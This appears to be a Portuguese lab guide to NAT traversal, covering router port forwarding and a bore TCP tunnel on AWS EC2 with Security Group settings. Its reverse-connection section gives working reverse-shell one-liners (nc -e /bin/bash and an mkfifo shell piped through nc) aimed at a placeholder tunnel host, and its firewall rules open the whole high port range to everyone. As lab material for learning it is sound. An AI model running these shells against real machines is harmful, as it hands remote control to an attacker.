# NAT e Túneis com bore na EC2
> Guia genérico de laboratório. Use placeholders e não exponha dados reais.
## 1. Problema do NAT
- Redes diferentes → conexão de entrada bloqueada pelo roteador.
- Soluções: Port Forwarding (com acesso ao roteador) ou túnel TCP (bore na EC2).
## 2. Port Forwarding (roteador)
1. Descobrir o gateway:
```bash
route -n
```
2. Acessar o painel do roteador.
3. Criar regra: porta pública `<PORTA_PUBLICA>` → `<IP_PRIVADO_LOCAL>:<PORTA_LOCAL>`.
## 3. Conexão com a EC2

```bash
chmod 400 <CAMINHO_CHAVE.pem>
ssh -i <CAMINHO_CHAVE.pem> ec2-user@<IP_PUBLICO_EC2>
```

Confirmar IP público atual (IMDSv2):
```bash
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/public-ipv4
```
> Instâncias sem Elastic IP podem mudar de IP ao reiniciar.

## 4. Instalação do bore na EC2

```bash
uname -m
# baixar o binário correspondente à arquitetura e mover para /usr/local/bin
```

Instalar `nc` (opcional, para testes locais):
```bash
dnf install -y nmap-ncat
```
## 5. Rede na AWS

Security Group (entrada):

| Tipo              | Protocolo | Porta      | Origem    |
| ----------------- | --------- | ---------- | --------- |
| SSH               | TCP       | 22         | 0.0.0.0/0 |
| TCP personalizado | TCP       | 7835       | 0.0.0.0/0 |
| TCP personalizado | TCP       | 1024-65535 | 0.0.0.0/0 |
- Network ACL: padrão da VPC.
- Tabela de rotas: `0.0.0.0/0` → Internet Gateway.
- Sub-rede pública com atribuição automática de IP público.
- Salvar as regras do Security Group.

## 6. Subir o servidor

```bash
nohup bore server > bore.log 2>&1 &
ss -tlnp | grep 7835
tail -f bore.log
```
## 7. Criar o túnel

Na máquina local:
```bash
nc -lvnp <PORTA_LOCAL>
bore local <PORTA_LOCAL> --to <IP_PUBLICO_EC2>
```
O bore informa a porta pública gerada (`<PORTA_BORE>`).

## 8. Conexão reversa (máquina remota de teste)

```bash
nc <IP_PUBLICO_EC2> <PORTA_BORE> -e /bin/bash
```
Ou com FIFO:
```bash
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <IP_PUBLICO_EC2> <PORTA_BORE> > /tmp/f
```
## 9. Verificação

- Logs do bore server na EC2 (`tail -f bore.log`).
- Listener `nc` na máquina local.
- Teste opcional com HTTP:
```bash
python3 -m http.server <PORTA_LOCAL>
curl http://<IP_PUBLICO_EC2>:<PORTA_BORE>
```
